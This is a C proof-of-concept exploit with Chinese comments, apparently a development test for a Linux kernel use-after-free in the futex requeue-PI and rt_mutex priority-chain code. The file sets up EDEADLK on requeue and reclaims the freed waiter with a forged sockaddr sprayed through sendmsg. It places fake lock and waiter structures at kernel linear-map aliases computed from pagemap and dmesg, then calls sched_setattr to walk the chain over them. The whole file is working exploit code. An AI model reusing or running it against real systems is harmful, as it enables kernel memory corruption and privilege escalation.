/* uaf32_test.c — EDEADLK 后用 sched_setattr 触发 rt_mutex_adjust_prio 链 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <sys/syscall.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain,*f_hold,*f_t2,*f_w2;
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk;
static volatile int waiter_tid;
static volatile int forged;
static void *fake_lock, *fake_task;
static uint64_t alias_lock, alias_task, linear_base;
static int sv[2];

static uint64_t pagemap_pfn(void *p){
  int fd=open("/proc/self/pagemap",O_RDONLY); if(fd<0) return 0;
  uint64_t e=0; off_t off=((uintptr_t)p/4096)*8;
  if(pread(fd,&e,8,off)!=8){ close(fd); return 0; }
  close(fd); if(!(e&(1ULL<<63))) return 0; return e&((1ULL<<55)-1);
}
static uint64_t sh(const char *c){
  FILE *f=popen(c,"r"); if(!f) return 0;
  char l[256]; uint64_t v=0;
  if(fgets(l,sizeof l,f)){ char *q=strstr(l,"0x"); if(!q) q=strstr(l,"ffffff"); if(q) v=strtoull(q,NULL,16); }
  pclose(f); return v;
}
static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t sched_runtime, sched_deadline, sched_period; };

static void *waiter_thread(void *x){
  (void)x;
  waiter_tid = gettid();
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=3;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("W: wait ret=%ld errno=%d tid=%d\n",w,errno,gettid());
  while(!done_edeadlk){ for(volatile int i=0;i<20000;i++); }
  /* 第二次进 futex_wait_requeue_pi：让 rt_mutex_init_waiter 把 W+0 设成 W (RB_CLEAR_NODE) */
  {
    struct timespec ts2; clock_gettime(CLOCK_MONOTONIC,&ts2); ts2.tv_nsec+=100000000; if(ts2.tv_nsec>=1000000000){ts2.tv_sec++;ts2.tv_nsec-=1000000000;}
    fop(f_w2,FUTEX_WAIT_REQUEUE_PI,0,&ts2,(void*)f_t2,0);
  }
  struct sockaddr_un sa; memset(&sa,0,sizeof sa); sa.sun_family=AF_UNIX;
  unsigned char *raw=(unsigned char*)&sa;
  *(uint64_t*)(raw+0x08)=0UL;
  *(uint64_t*)(raw+0x10)=alias_lock;   /* W->lock = fake lock */
  *(uint64_t*)(raw+0x18)=120ULL;       /* W->prio = 120 (> fake_waiter->prio=0) */
  *(uint64_t*)(raw+0x20)=0ULL;         /* W->deadline */
  struct iovec iov; char b[8]="x"; iov.iov_base=b; iov.iov_len=1;
  struct msghdr m; memset(&m,0,sizeof m);
  m.msg_name=&sa; m.msg_namelen=sizeof sa; m.msg_iov=&iov; m.msg_iovlen=1;
  sendmsg(sv[0],&m,MSG_DONTWAIT);
  forged=1;
  while(1){ for(volatile int i=0;i<20000;i++); }
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("O: chain ret=%ld\n",lch);
  return NULL;
}
int main(void){
  if(socketpair(AF_UNIX,SOCK_DGRAM,0,sv)) return 1;
  system("echo 0 > /proc/sys/kernel/kptr_restrict 2>/dev/null");
  fake_lock=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  fake_task=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  memset(fake_lock,0,4096); memset(fake_task,0,4096);
  { const char *e=getenv("GL_LINEAR"); linear_base = e ? strtoull(e,NULL,16) : sh("dmesg | grep -a '    memory  :' | head -1"); }
  alias_lock=linear_base + ((pagemap_pfn(fake_lock)<<12) - 0x40000000ULL);
  alias_task=linear_base + ((pagemap_pfn(fake_task)<<12) - 0x40000000ULL);
  *(volatile uint64_t*)((char*)fake_lock+0x08)=alias_lock+0x100;   /* rb_root */
  *(volatile uint64_t*)((char*)fake_lock+0x10)=alias_lock+0x100;   /* leftmost */
  *(volatile uint64_t*)((char*)fake_lock+0x100+0x00)=1ULL;
  *(volatile uint64_t*)((char*)fake_lock+0x100+0x40)=0ULL;   /* fake_waiter->prio = 0 */        /* fake_waiter: black, parent=NULL */
  *(volatile uint64_t*)((char*)fake_lock+0x100+0x38)=alias_lock;   /* fake_waiter->lock */
  *(volatile uint64_t*)((char*)fake_lock+0x18)=0ULL;
  *(volatile uint64_t*)((char*)fake_lock+0x60)=0x474c4f434b4c5251ULL;  /* GL_MAGIC_LOCK */  /* owner=NULL → 链处理完本跳后 return 0 */
  *(volatile uint64_t*)((char*)fake_lock+0x100+0x00)=1ULL;
  *(volatile uint64_t*)((char*)fake_lock+0x100+0x40)=0ULL;   /* fake_waiter->prio = 0 */        /* fake_waiter: black, parent=NULL */
  *(volatile uint64_t*)((char*)fake_lock+0x100+0x38)=alias_lock;
  *(volatile uint64_t*)((char*)fake_task+0x864)=0;
  *(volatile uint64_t*)((char*)fake_task+0x888)=0;
  printf("linear=0x%lx lock=0x%lx task=0x%lx\n",(unsigned long)linear_base,(unsigned long)alias_lock,(unsigned long)alias_task);
  printf("before: fakenode=0x%016lx leftmost=0x%016lx\n",
    (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x08),
    (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x10));
  fflush(stdout);
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_hold  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_t2    =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_w2    =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_t2=0; *f_w2=0;
  *f_target=0;*f_wait=0;*f_chain=0;*f_hold=0;
  pthread_t tw,to;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done_edeadlk=1;
  { int w=0; while(!forged && w<6000){ usleep(1000); w++; } }
  printf("main: forged=%d\n",forged); fflush(stdout);
  struct sched_attr_k at; 
  for(int i=0;i<2;i++){
    memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
    at.sched_nice = (i%2)? -5 : 5;
    errno=0;
    long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
    {
      uint64_t fl = *(volatile uint64_t*)((char*)fake_lock+0x100+0x08);
      uint64_t fr = *(volatile uint64_t*)((char*)fake_lock+0x100+0x10);
      uint64_t fn = *(volatile uint64_t*)((char*)fake_lock+0x100+0x00);
      if(fl || fr || fn != 1ULL){
        printf("[%d] fake_w: parent=0x%016lx left=0x%016lx right=0x%016lx\n",
               i,(unsigned long)fn,(unsigned long)fl,(unsigned long)fr);
        fflush(stdout);
      }
    }
    printf("sched_setattr[%d] ret=%ld errno=%d\n",i,sr,errno);
    printf("   page: node=0x%016lx leftmost=0x%016lx fake.parent=0x%016lx fake.left=0x%016lx fake.right=0x%016lx\n",
      (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x08),
      (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x10),
      (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x100+0x00),
      (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x100+0x08),
      (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x100+0x10));
    fflush(stdout);
    if(i==1){ printf("EARLY EXIT after 2 iters\n"); fflush(stdout); _exit(0); }
  }
  printf("after : fakenode=0x%016lx leftmost=0x%016lx fake_left=0x%016lx fake_right=0x%016lx\n",
    (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x08),
    (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x10),
    (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x100+0x08),
    (unsigned long)*(volatile uint64_t*)((char*)fake_lock+0x100+0x10));
  fflush(stdout);
  printf("done\n"); fflush(stdout);
  sleep(3);
  return 0;
}
